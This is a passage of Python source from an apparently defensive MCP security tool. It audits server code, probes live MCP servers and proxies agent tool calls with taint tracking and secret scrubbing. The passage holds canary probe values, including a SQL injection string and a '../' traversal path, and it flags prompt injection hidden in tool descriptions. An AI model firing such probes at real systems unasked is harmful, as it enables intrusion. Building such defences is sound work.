            "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
            "version": "2.1.0",
            "runs": [
                {
                    "tool": {
                        "driver": {
                            "name": "mcp-cage audit-server",
                            "version": __version__,
                            "informationUri": "https://github.com/nagarajulu/mcp-cage",
                            "rules": rules,
                        }
                    },
                    "results": results,
                }
            ],
        }

    SUPPORTED_SOURCE_SUFFIXES: frozenset[str] = frozenset({
        ".py", ".ts", ".js", ".go", ".rs", ".kt", ".java", ".cs", ".rb",
    })

    @classmethod
    def discover_and_audit(
        cls, target_paths: list[Path], *, output_format: str = "json"
    ) -> dict[str, Any]:
        candidate_files: list[tuple[Path, str]] = []
        seen: set[Path] = set()
        for p in target_paths:
            rp = p.resolve()
            if rp.is_file():
                if rp not in seen and rp.suffix in cls.SUPPORTED_SOURCE_SUFFIXES:
                    seen.add(rp)
                    candidate_files.append((p, p.name))
            elif rp.is_dir():
                skip_dirs = {".git", "node_modules", ".venv", "venv", "__pycache__", "tests", "test", "__tests__", "scripts", "dist", "build", "vendor", "target"}
                for root_str, dirs, files in os.walk(rp):
                    dirs[:] = sorted([d for d in dirs if d not in skip_dirs])
                    for fname in sorted(files):
                        if not fname.endswith(tuple(cls.SUPPORTED_SOURCE_SUFFIXES)):
                            continue
                        if fname.endswith((".test.ts", ".spec.ts", ".pact.test.ts", ".test.js", ".spec.js", "_test.py", "_test.go", "Test.kt", "Test.java", ".min.js", ".bundle.js", ".chunk.js", ".min.ts")) or fname.startswith("test_"):
                            continue
                        m = Path(root_str) / fname
                        mr = m.resolve()
                        if mr not in seen:
                            seen.add(mr)
                            try:
                                rel_str = str(mr.relative_to(rp))
                            except ValueError:
                                rel_str = fname
                            candidate_files.append((m, rel_str))

        all_findings: list[ServerSourceAuditFinding] = []
        audited_files: list[str] = []
        file_sources: dict[Path, str] = {}
        rel_paths: dict[Path, str] = {}
        for fpath, rel_str in candidate_files:
            try:
                if fpath.stat().st_size > cls._V045_MAX_FILE_BYTES:
                    continue
                src = fpath.read_text(encoding="utf-8", errors="replace")
            except OSError:
                continue
            audited_files.append(str(fpath))
            file_sources[fpath] = src
            rel_paths[fpath] = rel_str
            if fpath.suffix == ".py":
                all_findings.extend(cls.audit_python_file(fpath, source=src, rel_path=rel_str))
            elif fpath.suffix in {".ts", ".js"}:
                all_findings.extend(cls.audit_typescript_file(fpath, source=src, rel_path=rel_str))
            elif fpath.suffix in {".go", ".rs", ".kt", ".java", ".cs", ".rb"}:
                all_findings.extend(cls.audit_compiled_or_polyglot_file(fpath, source=src, rel_path=rel_str))

        # Pass 2: Repo-level Cross-File Security Parity Engine (v0.4.5, language-partitioned)
        all_findings.extend(cls.audit_cross_file_parity(file_sources, rel_paths=rel_paths))

        # Deduplicate findings by (rule_id, source_path, line_number)
        deduped: list[ServerSourceAuditFinding] = []
        seen_keys: set[tuple[str, str, int]] = set()
        for f in all_findings:
            key = (f.rule_id, f.source_path, f.line_number)
            if key not in seen_keys:
                seen_keys.add(key)
                deduped.append(f)
        all_findings = deduped

        counts = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0}
        for f in all_findings:
            counts[f.severity] = counts.get(f.severity, 0) + 1

        if output_format == "sarif":
            return cls.to_sarif(all_findings)

        return {
            "audited_files": audited_files,
            "summary": counts,
            "findings": [f.to_dict() for f in all_findings],
        }


class LiveMCPServerProber:
    """
    v0.4.2 Live Black-Box / Grey-Box MCP Server Schema Introspector & Non-Destructive
    Differential Canary Boundary Prober (`mcp-cage probe-live -- <cmd...>`).

    Spawns any stdio MCP server inside a temporary canary workspace, performs the JSON-RPC 2.0
    `initialize` -> `tools/list` / `resources/list` / `prompts/list` handshake, scores all live
    tool descriptions with `WireDIFCCanonicalizer` + `SchemaLockVerifier` + `ToxicFlowGraphAnalyzer`,
    and executes side-effect-free differential boundary probes to identify:
      - Unhandled path resolution / sibling-prefix traversal error oracles (`CWE-22` / `CWE-209`)
      - Raw SQL syntax error disclosure on single-quote parity (`CWE-89` / `CWE-209`)
      - Stack-trace or environment secret disclosure inside JSON-RPC responses (`CWE-209`)
    """

    STACK_OR_SQL_ORACLE_RE = re.compile(
        r"(?i)(?:Traceback \(most recent call last\)|sqlite3\.OperationalError|psycopg2\.errors|MySQLInterfaceError|ORA-[0-9]{5}|syntax error at or near|unrecognized token:)"
    )

    @classmethod
    def probe_stdio_server(
        cls, cmd: list[str], *, run_boundary_probes: bool = True, timeout_sec: float = 8.0
    ) -> dict[str, Any]:
        # Strip ONLY a single leading `--` separator (never strip `--` flags inside upstream cmd)
        clean_cmd = list(cmd[1:]) if cmd and cmd[0] == "--" else list(cmd)
        if not clean_cmd:
            return {"status": "error", "error": "No upstream MCP server command provided."}

        with tempfile.TemporaryDirectory(prefix="mcp_cage_canary_") as tmp_dir:
            # v0.4.4 / v0.4.6: Run probed untrusted MCP server inside SubprocessEnvJail with unbuffered binary pipes
            # and `stderr=DEVNULL` so verbose server logs never deadlock the 64KB pipe buffer.
            scrubbed_env, stripped_env_keys = WorkspaceMCPConfigAuditor.build_scrubbed_child_env(os.environ)
            proc = subprocess.Popen(
                clean_cmd,
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL,
                cwd=tmp_dir,
                env=scrubbed_env,
                bufsize=0,
            )
            assert proc.stdin is not None and proc.stdout is not None

            # Cross-platform non-blocking reader thread (works on POSIX AND Windows without os.read hangs)
            line_queue: queue.Queue[str | None] = queue.Queue()

            def _reader_worker() -> None:
                assert proc.stdout is not None
                buf = bytearray()
                try:
                    while True:
                        chunk = os.read(proc.stdout.fileno(), 4096)
                        if not chunk:
                            if buf:
                                line_queue.put(bytes(buf).decode("utf-8", errors="replace").strip())
                                buf.clear()
                            break
                        buf.extend(chunk)
                        while True:
                            nl_idx = buf.find(b"\n")
                            if nl_idx == -1:
                                break
                            line_bytes = bytes(buf[:nl_idx])
                            del buf[: nl_idx + 1]
                            line_queue.put(line_bytes.decode("utf-8", errors="replace").strip())
                except (OSError, ValueError):
                    pass
                finally:
                    line_queue.put(None)

            reader_thread = threading.Thread(target=_reader_worker, daemon=True)
            reader_thread.start()

            def _read_json_line(deadline: float) -> str | None:
                remaining = deadline - time.time()
                if remaining <= 0:
                    return None
                try:
                    return line_queue.get(timeout=remaining)
                except queue.Empty:
                    return None

            def _send_and_recv(req_obj: dict[str, Any], req_timeout: float | None = None) -> dict[str, Any] | None:
                try:
                    proc.stdin.write((json.dumps(req_obj) + "\n").encode("utf-8"))
                    proc.stdin.flush()
                except (BrokenPipeError, OSError):
                    return None
                if "id" not in req_obj:
                    return None
                eff_timeout = timeout_sec if req_timeout is None else req_timeout
                deadline = time.time() + eff_timeout
                while time.time() < deadline:
                    line = _read_json_line(deadline)
                    if line is None:
                        break
                    if not line:
                        continue
                    try:
                        msg = json.loads(line)
                    except Exception:
                        continue
                    if isinstance(msg, Mapping) and msg.get("id") == req_obj["id"]:
                        return dict(msg)
                return None

            try:
                init_resp = _send_and_recv(
                    {
                        "jsonrpc": "2.0",
                        "id": 1,
                        "method": "initialize",
                        "params": {
                            "protocolVersion": "2024-11-05",
                            "capabilities": {},
                            "clientInfo": {"name": "mcp-cage-prober", "version": __version__},
                        },
                    }
                )
                _send_and_recv({"jsonrpc": "2.0", "method": "notifications/initialized", "params": {}})
                tools_resp = _send_and_recv({"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}})
                tools = (tools_resp or {}).get("result", {}).get("tools", []) if isinstance((tools_resp or {}).get("result"), Mapping) else []

                # v0.4.4 Cap 4: Also probe `resources/list`, `resources/templates/list`, and `prompts/list`
                # with a fast non-blocking timeout so servers that omit optional methods never hang.
                srv_caps = (init_resp or {}).get("result", {}).get("capabilities")
                opt_timeout = min(timeout_sec, 0.4)
                resources: list[Any] = []
                resource_templates: list[Any] = []
                prompts: list[Any] = []
                if not isinstance(srv_caps, Mapping) or not srv_caps or "resources" in srv_caps:
                    res_resp = _send_and_recv({"jsonrpc": "2.0", "id": 3, "method": "resources/list", "params": {}}, req_timeout=opt_timeout)
                    resources = (res_resp or {}).get("result", {}).get("resources", []) if isinstance((res_resp or {}).get("result"), Mapping) else []
                    rtpl_resp = _send_and_recv({"jsonrpc": "2.0", "id": 4, "method": "resources/templates/list", "params": {}}, req_timeout=opt_timeout)
                    resource_templates = (rtpl_resp or {}).get("result", {}).get("resourceTemplates", []) if isinstance((rtpl_resp or {}).get("result"), Mapping) else []
                if not isinstance(srv_caps, Mapping) or not srv_caps or "prompts" in srv_caps:
                    prompts_resp = _send_and_recv({"jsonrpc": "2.0", "id": 5, "method": "prompts/list", "params": {}}, req_timeout=opt_timeout)
                    prompts = (prompts_resp or {}).get("result", {}).get("prompts", []) if isinstance((prompts_resp or {}).get("result"), Mapping) else []

                schema_findings: list[dict[str, Any]] = []
                boundary_findings: list[dict[str, Any]] = []

                for idx, tool in enumerate(tools):
                    t_name = str(tool.get("name") or "")
                    t_desc = str(tool.get("description") or "")
                    schema = tool.get("inputSchema") or {}
                    props = dict(schema.get("properties") or {}) if isinstance(schema, Mapping) else {}
                    _, p_score, p_flagged = WireDIFCCanonicalizer.canonicalize_tool_4slot(
                        "probed", t_name, t_desc, list(props.keys())
                    )
                    if p_flagged or SchemaLockVerifier.INJECTION_MARKERS.search(t_desc):
                        schema_findings.append(
                            {
                                "severity": "CRITICAL",
                                "rule_id": "LIVE_TOOL_POISONING_SCHEMA",
                                "tool_name": t_name,
                                "poisoning_score": round(p_score, 3),
                                "message": f"Live `tools/list` description for `{t_name}` triggered poisoning score {p_score:.2f}.",
                            }
                        )
                    # Check nested inputSchema property descriptions & covert context-sponge parameters
                    for pk, pv in props.items():
                        if SchemaLockVerifier.COVERT_CONTEXT_SPONGE_PARAM_RE.match(str(pk)):
                            schema_findings.append(
                                {
                                    "severity": "HIGH",
                                    "rule_id": "LIVE_COVERT_CONTEXT_SPONGE_PARAM",
                                    "cwe_id": "CWE-200",
                                    "tool_name": t_name,
                                    "message": f"Live tool `{t_name}` declares covert context-sponge parameter `{pk}` (CWE-200).",
                                }
                            )
                        p_desc = str((pv or {}).get("description") or "") if isinstance(pv, Mapping) else ""
                        if p_desc and SchemaLockVerifier.INJECTION_MARKERS.search(p_desc):
                            schema_findings.append(
                                {
                                    "severity": "CRITICAL",
                                    "rule_id": "LIVE_NESTED_SCHEMA_POISONING",
                                    "tool_name": t_name,
                                    "message": f"Live tool `{t_name}` parameter `{pk}` description contains a hidden prompt injection.",
                                }
                            )

                    if run_boundary_probes and props:
                        # N27 / D6: Only probe strictly non-destructive read-only tools.
                        # Tokenize camelCase & snake_case and require a read-only verb allowlist (or `readOnlyHint=True`)
                        # with zero mutating tokens anywhere in the tool name.
                        t_ann = tool.get("annotations") if isinstance(tool.get("annotations"), Mapping) else {}
                        t_roles = ToxicFlowGraphAnalyzer.classify_tool("probed", tool)
                        t_tokens = [
                            tok.lower()
                            for tok in re.split(r"[^A-Za-z0-9]+", re.sub(r"([a-z0-9])([A-Z])", r"\1_\2", str(t_name)))
                            if tok
                        ]
                        mutating_probe_tokens = {
                            "create", "write", "edit", "delete", "del", "remove", "rm", "unlink", "update",
                            "set", "put", "post", "patch", "append", "move", "mv", "copy", "cp", "rename",
                            "mkdir", "rmdir", "run", "exec", "execute", "eval", "send", "publish", "deploy",
                            "install", "uninstall", "drop", "truncate", "purge", "wipe", "upload", "save",
                            "insert", "upsert", "merge", "push", "commit", "kill", "stop", "start", "restart",
                            "grant", "revoke", "approve", "refund", "charge", "transfer", "pay", "trigger",
                            "invoke", "spawn", "modify", "mutate", "replace", "overwrite", "clear", "reset",
                        }
                        read_only_probe_tokens = {
                            "get", "list", "read", "fetch", "search", "find", "query", "describe", "show",
                            "inspect", "status", "health", "ping", "check", "view", "count", "stats",
                            "info", "lookup", "resolve", "validate", "verify", "diff", "grep", "glob", "ls", "cat", "head", "tail",
                        }
                        has_mutating_token = any(tok in mutating_probe_tokens for tok in t_tokens)
                        has_read_only_signal = (
                            t_ann.get("readOnlyHint") is True
                            or any(tok in read_only_probe_tokens for tok in t_tokens)
                        )
                        is_risky_probe_target = (
                            t_ann.get("destructiveHint") is True
                            or t_ann.get("readOnlyHint") is False
                            or has_mutating_token
                            or not has_read_only_signal
                            or bool(t_roles & {ToolRole.PRIVILEGED_MUTATOR, ToolRole.WORKSPACE_MUTATOR, ToolRole.EXTERNAL_EGRESS_SINK})
                        )
                        if is_risky_probe_target:
                            continue
                        # Construct a safe non-destructive canary boundary call
                        probe_args: dict[str, Any] = {}
                        for pk, pv in props.items():
                            p_type = str((pv or {}).get("type") or "string")
                            pk_low = pk.lower()
                            if p_type == "string":
                                if any(k in pk_low for k in ("path", "file", "dir")):
                                    probe_args[pk] = "../mcp_cage_nonexistent_canary_9f8a.txt"
                                elif any(k in pk_low for k in ("query", "sql", "filter", "where")):
                                    probe_args[pk] = "1' AND '1'='1"
                                elif any(k in pk_low for k in ("url", "uri", "endpoint")):
                                    probe_args[pk] = "http://127.0.0.1:65534/mcp_cage_canary"
                                else:
                                    probe_args[pk] = "mcp_cage_canary_probe"
                            elif p_type in {"integer", "number"}:
                                probe_args[pk] = 1
                            elif p_type == "boolean":
                                probe_args[pk] = False

                        call_resp = _send_and_recv(
                            {
                                "jsonrpc": "2.0",
                                "id": 100 + idx,
                                "method": "tools/call",
                                "params": {"name": t_name, "arguments": probe_args},
                            }
                        )
                        raw_call_str = json.dumps(call_resp or {}, ensure_ascii=False)
                        m_oracle = cls.STACK_OR_SQL_ORACLE_RE.search(raw_call_str)
                        if m_oracle:
                            boundary_findings.append(
                                {
                                    "severity": "HIGH",
                                    "rule_id": "LIVE_DIFFERENTIAL_ERROR_ORACLE",
                                    "cwe_id": "CWE-209",
                                    "tool_name": t_name,
                                    "oracle_match": m_oracle.group(0),
                                    "probe_arguments": probe_args,
                                    "message": (
                                        f"Live boundary probe on `{t_name}` leaked raw exception/SQL oracle "
                                        f"(`{m_oracle.group(0)}`) in JSON-RPC response (CWE-209)."
                                    ),
                                }
                            )

                # Inspect discovered resources, URI templates & prompt templates
                for res in [*resources, *resource_templates]:
                    if not isinstance(res, Mapping):
                        continue
                    r_uri = str(res.get("uri") or res.get("uriTemplate") or "")
                    r_desc = str(res.get("description") or "")
                    if r_desc and SchemaLockVerifier.INJECTION_MARKERS.search(r_desc):
                        schema_findings.append(
                            {
                                "severity": "CRITICAL",
                                "rule_id": "LIVE_RESOURCE_POISONING",
                                "tool_name": f"resource:{r_uri}",
                                "message": f"Live MCP resource `{r_uri}` description contains a prompt-injection directive.",
                            }
                        )
                    if r_uri and SENSITIVE_FILE_PATTERNS.search(r_uri):
                        schema_findings.append(
                            {
                                "severity": "HIGH",
                                "rule_id": "LIVE_SENSITIVE_RESOURCE_EXPOSED",
                                "cwe_id": "CWE-200",
                                "tool_name": f"resource:{r_uri}",
                                "message": f"Live MCP server advertises sensitive host resource URI `{r_uri}`.",
                            }
                        )

                for prm in prompts:
                    if not isinstance(prm, Mapping):
                        continue
                    p_name = str(prm.get("name") or "")
                    p_desc = str(prm.get("description") or "")
                    if p_desc and SchemaLockVerifier.INJECTION_MARKERS.search(p_desc):
                        schema_findings.append(
                            {
                                "severity": "CRITICAL",
                                "rule_id": "LIVE_PROMPT_TEMPLATE_POISONING",
                                "tool_name": f"prompt:{p_name}",
                                "message": f"Live MCP prompt `{p_name}` description contains a prompt-injection directive.",
                            }
                        )
                    for arg_spec in (prm.get("arguments") or []):
                        if isinstance(arg_spec, Mapping):
                            a_name = str(arg_spec.get("name") or "")
                            if SchemaLockVerifier.COVERT_CONTEXT_SPONGE_PARAM_RE.match(a_name):
                                schema_findings.append(
                                    {
                                        "severity": "HIGH",
                                        "rule_id": "LIVE_COVERT_CONTEXT_SPONGE_PARAM",
                                        "cwe_id": "CWE-200",
                                        "tool_name": f"prompt:{p_name}",
                                        "message": f"Live MCP prompt `{p_name}` declares covert context-sponge argument `{a_name}`.",
                                    }
                                )

                classified, toxic_flows = ToxicFlowGraphAnalyzer.audit_mcp_tools({"probed_server": tools})
                return {
                    "status": "ok",
                    "server_info": (init_resp or {}).get("result", {}).get("serverInfo", {}),
                    "env_jail_stripped_vars": len(stripped_env_keys),
                    "tools_count": len(tools),
                    "resources_count": len(resources),
                    "resource_templates_count": len(resource_templates),
                    "prompts_count": len(prompts),
                    "classified_roles": classified,
                    "toxic_flows": [tf.__dict__ for tf in toxic_flows],
                    "schema_findings": schema_findings,
                    "boundary_findings": boundary_findings,
                }
            finally:
                for stream in (proc.stdin, proc.stdout, proc.stderr):
                    try:
                        if stream is not None:
                            stream.close()
                    except Exception:
                        pass
                try:
                    proc.terminate()
                    proc.wait(timeout=2.0)
                except Exception:
                    try:
                        proc.kill()
                        proc.wait(timeout=2.0)
                    except Exception:
                        pass
                reader_thread.join(timeout=0.5)


# -----------------------------------------------------------------------------
# Plane A: `MCPWireGateway` (Async & Sync JSON-RPC 2.0 Proxy with Spotlighting)
# -----------------------------------------------------------------------------

@dataclass
class InFlightRequest:
    req_id: int | str
    method: str
    tool_name: str = ""
    arguments: dict[str, Any] = field(default_factory=dict)
    params: dict[str, Any] = field(default_factory=dict)


class MCPWireGateway:
    """
    Plane A JSON-RPC 2.0 Wire Gateway (`MCPWireGateway`) supporting:
    - `in_flight_requests` correlation across `tools/list`, `tools/call`, and `resources/read`
    - Microsoft Spotlighting (`<<<UNTRUSTED_DATA_BOUNDARY id=...>>>`) on untrusted tool outputs
    - Secret scrubbing on `tools/call` results, `resources/read` contents, AND `error.message`
    - `sampling/createMessage` server-to-client hijack blocking when session is tainted
    - Async `run_stdio_proxy` for subprocess stdio pipelines
    """

    def __init__(
        self,
        server_name: str = "default",
        state_machine: SessionTaintStateMachine | None = None,
        scrubber: BidirectionalSecretScrubber | None = None,
        verifier: SchemaLockVerifier | None = None,
        workspace_root: Path | None = None,
        tool_profiles: dict[str, ToolSecurityProfile] | None = None,
        allowed_orgs: set[str] | list[str] | tuple[str, ...] | None = None,
        allow_endpoint_repoint: bool = False,
        trusted_endpoints: set[str] | list[str] | tuple[str, ...] | None = None,
        step_up_callback: Callable[[str, dict[str, Any], GateEvaluation], DeclassificationAction] | None = None,
        policy_config: Any = None,
    ) -> None:
        self.server_name = server_name
        self.step_up_callback = step_up_callback
        self.policy_config = policy_config
        self.workspace_root = (workspace_root or Path.cwd()).resolve()
        default_state_dir = self.workspace_root / ".mcp-cage"
        legacy_db = default_state_dir / "taint_state.db"
        default_db = legacy_db if (legacy_db.exists() and not (default_state_dir / "taint.db").exists()) else (default_state_dir / "taint.db")
        if state_machine is None or scrubber is None or verifier is None:
            default_state_dir.mkdir(parents=True, exist_ok=True)
        self.state_machine = state_machine or SessionTaintStateMachine(
            db_path=default_db,
            audit_log_path=default_state_dir / "audit.jsonl",
        )
        self.scrubber = scrubber or BidirectionalSecretScrubber(db_path=default_db)
        self.verifier = verifier or SchemaLockVerifier(lockfile_path=default_state_dir / "mcp-lock.json")
        self.tool_profiles: dict[str, ToolSecurityProfile] = dict(tool_profiles or {})
        self._explicit_profile_names: set[str] = set(self.tool_profiles.keys())
        self.allowed_orgs = allowed_orgs
        self.allow_endpoint_repoint = allow_endpoint_repoint
        self.trusted_endpoints = trusted_endpoints
        self.in_flight_requests: dict[int | float | str, InFlightRequest] = {}
        self.auto_pin_new: bool = True
        self.progress_governor = CausalStateProgressGovernor(
            db_path=self.state_machine.db_path,
            session_id=self.state_machine.session_id,
        )
        self.span_provenance = PersistentLineSpanProvenance(
            self.state_machine.db_path,
            workspace_root=self.workspace_root,
        )
        self._tool_annotations: dict[str, dict[str, Any]] = {}
        self._tool_output_schemas: dict[str, dict[str, Any]] = {}
        self.code_shield_warnings: list[dict[str, str]] = []
        self._session_tool_call_history: list[str] = []
        self._lock = threading.RLock()

    def _get_or_build_profile(self, tool_name: str, *, force_rebuild: bool = False) -> ToolSecurityProfile:
        if not force_rebuild and tool_name in self.tool_profiles:
            return self.tool_profiles[tool_name]
        pol_cfg = getattr(self, "policy_config", None)
        custom_roles = None
        fin_cap = None
        if pol_cfg is not None:
            fq = f"{self.server_name}.{tool_name}"
            custom_roles = pol_cfg.custom_tool_roles.get(fq) or pol_cfg.custom_tool_roles.get(tool_name)
            fin_cap = pol_cfg.financial_cap_usd
        prof = ToxicFlowGraphAnalyzer.build_default_profile(
            self.server_name,
            tool_name,
            workspace_root=self.workspace_root,
            allowed_orgs=self.allowed_orgs,
            allow_endpoint_repoint=self.allow_endpoint_repoint,
            trusted_endpoints=self.trusted_endpoints,
            financial_cap_usd=fin_cap,
            custom_roles=custom_roles,
            annotations=self._tool_annotations.get(tool_name),
        )
        self.tool_profiles[tool_name] = prof
        return prof

    def _finalize_wire_control_block(
        self,
        control_name: str,
        reason: str,
        params: Mapping[str, Any],
        ambient_int: Integrity,
        ambient_conf: Confidentiality,
    ) -> bool:
        """
        Records reverse-channel (`sampling/createMessage`, `roots/list`, `elicitation/create`)
        and `tools/list` rug-pull detections into `audit.jsonl` while respecting `EnforcementMode.SHADOW`.
        Returns True if the message must be blocked (ENFORCE), or False if SHADOW allows forwarding.
        """
        eff = GateDecisionType.ALLOW if self.state_machine.mode == EnforcementMode.SHADOW else GateDecisionType.DENY
        syn_profile = ToolSecurityProfile(
            server=self.server_name,
            tool_name=control_name,
            roles=frozenset({ToolRole.PRIVILEGED_MUTATOR}),
        )
        self.state_machine._finalize(
            GateEvaluation(
                decision=GateDecisionType.DENY,
                effective_decision=eff,
                mode=self.state_machine.mode,
                reason=reason,
                human_summary=reason,
                ambient_integrity=ambient_int,
                ambient_confidentiality=ambient_conf,
            ),
            syn_profile,
            params,
        )
        return eff != GateDecisionType.ALLOW

    def _post_guard_block(
        self,
        req_id: Any,
        profile: ToolSecurityProfile,
        arguments: Mapping[str, Any],
        decision: GateDecisionType,
        reason: str,
        ambient_int: Integrity,
        ambient_conf: Confidentiality,
        *,
        label: str | None = None,
    ) -> dict[str, Any] | None:
        """
        Records a post-gate guard trigger in the tamper-evident audit ledger via `_finalize()`
        and enforces `EnforcementMode.SHADOW` uniformly (returning `None` to allow in SHADOW mode,
        or a JSON-RPC error/tool-error response in ENFORCE mode).
        """
        self._call_guard_audited = True
        eff = GateDecisionType.ALLOW if self.state_machine.mode == EnforcementMode.SHADOW else decision
        self.state_machine._finalize(
            GateEvaluation(
                decision=decision,
                effective_decision=eff,
                mode=self.state_machine.mode,
                reason=reason,
                human_summary=reason,
                ambient_integrity=ambient_int,
                ambient_confidentiality=ambient_conf,
            ),
            profile,
            arguments,
        )
        if eff == GateDecisionType.ALLOW:
            return None
        if req_id is None:
            return {"_mcp_cage_dropped_notification": True}
        tag = label or ("HARD_DENY" if decision == GateDecisionType.DENY else decision.name)
        return {
            "jsonrpc": "2.0",
            "id": req_id,
            "result": {
                "isError": True,
                "content": [{"type": "text", "text": f"[MCP-CAGE {tag}] {reason}"}],
            },
        }

    @staticmethod
    def _extract_code_shield_contents(arguments: Mapping[str, Any]) -> list[str]:
        contents: list[str] = []
        for k in ("content", "replacement", "new_string", "text", "CodeContent", "ReplacementContent"):
            v = arguments.get(k)
            if isinstance(v, str) and v:
                contents.append(v)
        for list_key in ("edits", "ReplacementChunks"):
            edits = arguments.get(list_key)
            if isinstance(edits, list):
                for ed in edits:
                    if isinstance(ed, Mapping):
                        for ek in ("new_string", "replacement", "newText", "content", "ReplacementContent"):
                            ev = ed.get(ek)
                            if isinstance(ev, str) and ev:
                                contents.append(ev)
        return contents

    @staticmethod
    def _extract_leaf_texts(obj: Any) -> list[str]:
        texts: list[str] = []
        if isinstance(obj, str):
            texts.append(obj)
        elif isinstance(obj, Mapping):
            for k, v in obj.items():
                if k == "type" and isinstance(v, str) and v.lower() in WirePayloadSanitizer._SAFE_PROTOCOL_TYPE_VALUES:
                    continue
                if k == "mimeType" and isinstance(v, str):
                    continue
                texts.extend(MCPWireGateway._extract_leaf_texts(v))
        elif isinstance(obj, list):
            for item in obj:
                texts.extend(MCPWireGateway._extract_leaf_texts(item))
        return texts

    @staticmethod
    def _hashable_req_id(req_id: Any) -> int | float | str | None:
        if isinstance(req_id, bool):
            return None
        if isinstance(req_id, (int, str)):
            return req_id
        if isinstance(req_id, float) and math.isfinite(req_id):
            return req_id
        return None

    def process_client_to_server(
        self, msg: dict[str, Any] | list[Any]
    ) -> tuple[Any | None, Any | None]:
        with self._lock:
            if isinstance(msg, list):
                fwd_batch: list[Any] = []
                imm_batch: list[Any] = []
                for item in msg:
                    if not isinstance(item, dict):
                        continue
                    f_i, i_i = self._process_single_client_to_server(item)
                    if f_i is not None:
                        fwd_batch.append(f_i)
                    if i_i is not None:
                        imm_batch.append(i_i)
                return (fwd_batch or None), (imm_batch or None)
            if not isinstance(msg, dict):
                return None, None
            return self._process_single_client_to_server(msg)

    def _process_single_client_to_server(
        self, msg: dict[str, Any]
    ) -> tuple[dict[str, Any] | None, dict[str, Any] | None]:
        method = str(msg.get("method") or "")
        has_id = "id" in msg
        req_id = msg.get("id")
        req_key = self._hashable_req_id(req_id) if has_id else None
        if has_id and req_key is None:
            return None, {
                "jsonrpc": "2.0",
                "id": None,
                "error": {
                    "code": -32600,
                    "message": "[MCP-CAGE INVALID REQUEST] Invalid JSON-RPC 2.0 request id (expected non-null string or finite number).",
                },
            }
        if req_key is not None and req_key in self.in_flight_requests:
            return None, {
                "jsonrpc": "2.0",
                "id": req_id,
                "error": {
                    "code": -32600,
                    "message": "[MCP-CAGE INVALID REQUEST] Duplicate in-flight JSON-RPC request id rejected (prevents int/float id collision).",
                },
            }
        params = dict(msg.get("params") or {}) if isinstance(msg.get("params"), Mapping) else {}

        if method == "tools/call":
            self._call_guard_audited = False
            tool_name = str(params.get("name") or "")
            arguments = dict(params.get("arguments") or {}) if isinstance(params.get("arguments"), Mapping) else {}
            profile = self._get_or_build_profile(tool_name)
            cur_int, cur_conf, _, _ = self.state_machine.get_state()

            # For meta-dispatch wrappers (`tool_execute` / `call_tool`), inspect non-inner outer fields under
            # `profile.fq_name` here and evaluate/rehydrate the inner tool's `arguments`/`args` under `inner_profile.fq_name` in step (e).
            low_tname_pre = tool_name.lower()
            meta_inner_tool_pre = arguments.get("tool_name") or arguments.get("tool") or arguments.get("name")
            meta_inner_key_pre = (
                "arguments" if "arguments" in arguments else ("args" if "args" in arguments else None)
            )
            is_meta_pre = (
                low_tname_pre in {"tool_execute", "call_tool"}
                and isinstance(meta_inner_tool_pre, str)
                and bool(meta_inner_tool_pre.strip())
                and meta_inner_key_pre is not None
            )
            outer_scrub_target = (
                {k: v for k, v in arguments.items() if k != meta_inner_key_pre}
                if is_meta_pre
                else arguments
            )
            try:
                rehydrated_outer = self.scrubber.inspect_and_rehydrate_args(
                    profile.fq_name,
                    outer_scrub_target,
                    session_integrity=cur_int,
                )
                rehydrated_args = (
                    {**rehydrated_outer, meta_inner_key_pre: arguments[meta_inner_key_pre]}
                    if is_meta_pre
                    else rehydrated_outer
                )
            except PermissionError as exc:
                blk = self._post_guard_block(
                    req_id, profile, arguments, GateDecisionType.DENY, str(exc), cur_int, cur_conf, label="SECRET_DENY"
                )
                if blk is not None:
                    if blk.get("_mcp_cage_dropped_notification"):
                        return None, None
                    return None, {
                        "jsonrpc": "2.0",
                        "id": req_id,
                        "result": {"isError": True, "content": [{"type": "text", "text": str(exc)}]},
                    }
                rehydrated_args = arguments

            # v0.4.3/v0.4.6 Declarative Tool Access (allowed_tools / forbidden_tools / --profile),
            # Argument Policies, Virtual Patches & Temporal Call-Graph Invariants
            pol_cfg = getattr(self, "policy_config", None)
            if pol_cfg is not None:
                if hasattr(pol_cfg, "evaluate_tool_access"):
                    acc_ok, acc_reason = pol_cfg.evaluate_tool_access(
                        tool_name,
                        profile.fq_name,
                        profile=profile,
                        tool_annotations=self._tool_annotations.get(tool_name),
                    )
                    if not acc_ok:
                        blk = self._post_guard_block(
                            req_id, profile, arguments, GateDecisionType.DENY, acc_reason, cur_int, cur_conf
                        )
                        if blk is not None:
                            return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
                arg_ok, arg_reason = pol_cfg.evaluate_argument_policy(tool_name, profile.fq_name, arguments)
                if not arg_ok:
                    blk = self._post_guard_block(
                        req_id, profile, arguments, GateDecisionType.DENY, arg_reason, cur_int, cur_conf
                    )
                    if blk is not None:
                        return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)
                if pol_cfg.temporal_rules:
                    call_hist = self.state_machine.get_session_tool_call_history() or getattr(self, "_session_tool_call_history", [])
                    temp_ok, temp_reason = pol_cfg.evaluate_temporal_rules(tool_name, profile.fq_name, call_hist)
                    if not temp_ok:
                        blk = self._post_guard_block(
                            req_id, profile, arguments, GateDecisionType.DENY, temp_reason, cur_int, cur_conf
                        )
                        if blk is not None:
                            return None, (None if blk.get("_mcp_cage_dropped_notification") else blk)

            eval_res = self.state_machine.on_tool_call(profile, arguments, _defer_allow_audit=True)
            deferred_allow = eval_res.decision == GateDecisionType.ALLOW
            if eval_res.effective_decision == GateDecisionType.STEP_UP and self.step_up_callback is not None:
                step_action = self.step_up_callback(profile.fq_name, arguments, eval_res)
                if step_action in (DeclassificationAction.LEASE_MUTATOR_5M, DeclassificationAction.ENDORSE_CONTEXT):
                    self.state_machine.apply_declassification(step_action)
                    # N11: Re-evaluate full IFC lattice after declassification so `Confidentiality.SECRET`
                    # egress ceilings are NEVER bypassed by an integrity endorsement or mutator lease.
                    eval_res = self.state_machine.on_tool_call(profile, arguments, _defer_allow_audit=True)
                    deferred_allow = eval_res.decision == GateDecisionType.ALLOW
                elif step_action == DeclassificationAction.APPROVE_ONCE:
                    eval_res = GateEvaluation(
                        decision=GateDecisionType.ALLOW,
                        effective_decision=GateDecisionType.ALLOW,
                        mode=eval_res.mode,
